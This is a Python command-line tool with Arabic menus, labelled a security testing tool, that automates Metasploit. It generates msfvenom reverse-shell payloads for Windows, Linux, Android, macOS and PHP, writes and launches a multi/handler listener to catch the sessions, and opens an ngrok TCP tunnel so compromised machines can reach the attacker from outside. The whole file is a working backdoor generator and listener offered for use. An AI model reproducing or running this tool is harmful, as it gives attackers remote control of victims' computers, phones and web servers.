import sys
import time
import os
from colorama import init, Fore, Style

# تهيئة colorama
init(autoreset=True)

def print_banner():
    banner = [
        "                 ______                            ___ ",
        "                (______)                          / __)  ",
        "                 _     _ ____ ____  ____  _____ _| |__   ",
        "                | |   | / ___)    \\|  _ \\| ___ (_   __)  ",
        "                | |__/ / |   | | | | | | | | ____| | |     ",
        "                |_____/|_|   |_|_|_|_| |_|_____) |_|     ",
    ]
    colors = [Fore.CYAN, Fore.BLUE, Fore.MAGENTA, Fore.GREEN, Fore.YELLOW, Fore.RED]

    for i, line in enumerate(banner):
        print(colors[i % len(colors)] + line + Style.RESET_ALL)
        time.sleep(0.2)

    print(Fore.YELLOW + "\n Information Systems Security Testing Tool V1 \n" + Style.RESET_ALL)

def install_requirements():
    print(Fore.GREEN + "[*] تثبيت المتطلبات الأساسية..." + Style.RESET_ALL)
    os.system("sudo apt update && sudo apt install -y metasploit-framework python3 python3-tk")
    print(Fore.GREEN + "[✔] تم التثبيت بنجاح!" + Style.RESET_ALL)

def generate_payload():
    platforms = {
        "1": ("windows/meterpreter/reverse_tcp", ".exe"),
        "2": ("linux/x86/meterpreter/reverse_tcp", ""),
        "3": ("android/meterpreter/reverse_tcp", ".apk"),
        "4": ("osx/x86/shell_reverse_tcp", ""),
        "5": ("php/meterpreter_reverse_tcp", ".php"),
    }

    print(Fore.MAGENTA + "\nاختر نوع البايلود:" + Style.RESET_ALL)
    for k, v in platforms.items():
        print(Fore.CYAN + f"{k}) {v[0]}" + Style.RESET_ALL)

    choice = input(Fore.YELLOW + ">> " + Style.RESET_ALL).strip()
    if choice not in platforms:
        print(Fore.RED + "اختيار غير صحيح." + Style.RESET_ALL)
        return

    payload, ext = platforms[choice]

    lhost = input(Fore.YELLOW + "ادخل الـ LHOST (IP جهازك): " + Style.RESET_ALL).strip()
    lport = input(Fore.YELLOW + "ادخل الـ LPORT (المنفذ): " + Style.RESET_ALL).strip()
    filename = input(Fore.YELLOW + f"ادخل اسم ملف الإخراج (بدون الامتداد، سيتم اضافته {ext}): " + Style.RESET_ALL).strip() + ext

    print(Fore.GREEN + f"\n[*] جاري توليد البايلود {filename} ..." + Style.RESET_ALL)

    if ext == ".exe":
        msfvenom_cmd = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f exe -o {filename}"
    elif ext == ".apk":
        msfvenom_cmd = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} R > {filename}"
    elif ext == ".php":
        msfvenom_cmd = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f raw -o {filename}"
    else:
        msfvenom_cmd = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f raw -o {filename}"

    os.system(msfvenom_cmd)

    print(Fore.GREEN + f"\n[✔] تم توليد البايلود: {filename}" + Style.RESET_ALL)

    start_listener(payload, lhost, lport)

def start_listener(payload, lhost, lport):
    print(Fore.GREEN + f"\n[*] بدء الاستماع على {lhost}:{lport} ..." + Style.RESET_ALL)

    handler_script = f"""
use exploit/multi/handler
set payload {payload}
set LHOST {lhost}
set LPORT {lport}
set ExitOnSession false
exploit -j
"""

    with open("handler.rc", "w") as f:
        f.write(handler_script)

    print(Fore.GREEN + "[*] تشغيل msfconsole مع multi/handler ..." + Style.RESET_ALL)
    os.system("msfconsole -r handler.rc")

def start_ngrok():
    print(Fore.GREEN + "[*] تشغيل ngrok (تأكد أن ngrok مثبت ومسجل دخول)." + Style.RESET_ALL)
    port = input(Fore.YELLOW + "ادخل المنفذ المحلي لنفق TCP (مثلاً 4444): " + Style.RESET_ALL).strip()
    os.system(f"ngrok tcp {port}")

def main_menu():
    print_banner()
    while True:
        print(Fore.GREEN + "\nاختر خيار:" + Style.RESET_ALL)
        print(Fore.MAGENTA + "1) تثبيت المتطلبات")
        print("2) توليد بايلود وتشغيل الاستماع")
        print("3) تشغيل ngrok TCP")
        print("4) خروج" + Style.RESET_ALL)

        choice = input(Fore.CYAN + ">> " + Style.RESET_ALL).strip()
        if choice == "1":
            install_requirements()
        elif choice == "2":
            generate_payload()
        elif choice == "3":
            start_ngrok()
        elif choice == "4":
            print(Fore.RED + "وداعًا!" + Style.RESET_ALL)
            break
        else:
            print(Fore.RED + "اختيار غير صحيح، حاول مرة أخرى." + Style.RESET_ALL)

if __name__ == "__main__":
    main_menu()

